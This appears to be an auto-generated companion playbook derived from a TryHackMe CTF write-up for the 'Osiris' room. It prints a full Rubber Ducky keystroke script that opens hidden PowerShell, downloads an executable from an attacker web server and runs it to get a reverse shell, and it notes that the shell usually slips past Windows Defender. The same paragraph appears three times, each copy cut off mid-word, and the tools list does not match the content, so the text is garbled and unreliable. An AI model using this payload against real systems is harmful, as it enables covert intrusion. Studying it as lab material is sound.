# Osiris

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C30805AA603336C2`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/osiris.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/osiris.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

The machine won't respond to scans, but as the description says, tftp is open. This first requires that you have a tftp client, on the attack box install using sudo apt install tftp, then connect using tftp , however first we need a script. To exploit rubberducky, I used the script below. This uses reverse_ssh, my revshell of choice, which is typically ignored by windows defender and other protection mechanisms. I put the above in a file named script, then connected over tftp and ran put script to put it in place. For this to work, a local webserver on port 1234 allows client.exe to be downloaded, and I got a shell connection in seconds. On the machine as alcrez the first flag is in their de

## Concept

The machine won't respond to scans, but as the description says, tftp is open. This first requires that you have a tftp client, on the attack box install using sudo apt install tftp, then connect using tftp , however first we need a script. To exploit rubberducky, I used the script below. This uses reverse_ssh, my revshell of choice, which is typically ignored by windows defender and other protection mechanisms. I put the above in a file named script, then connected over tftp and ran put script to put it in place. For this to work, a local webserver on port 1234 allows client.exe to be downloaded, and I got a shell connection in seconds. On the machine as alcrez the first flag is in their de

## Objective

Reproduce the documented solution for Osiris and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Flag 1 - Initial Foothold

## Tools

file, openssl

## Phases

### flag_recovery: Flag 1 - Initial Foothold

The machine won't respond to scans, but as the description says, tftp is open. This first requires that you have a tftp client, on the attack box install using sudo apt install tftp, then connect using tftp , however first we need a script. To exploit rubberducky, I used the script below. This uses reverse_ssh, my revshell of choice, which is typically ignored by windows defender and other protection mechanisms. I put the above in a file named script, then connected over tftp and ran put script

Documented artifact:
DELAY 1000
GUI r
DELAY 200
STRING powershell -W hidden
ENTER
DELAY 3000
STRING Invoke-WebRequest http://{target_ip}:1234/client.exe -outfile c:\windows\temp\c.exe
ENTER
DELAY 3000
STRING c:\windows\temp\c.exe
ENTER

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/osiris.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/osiris.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
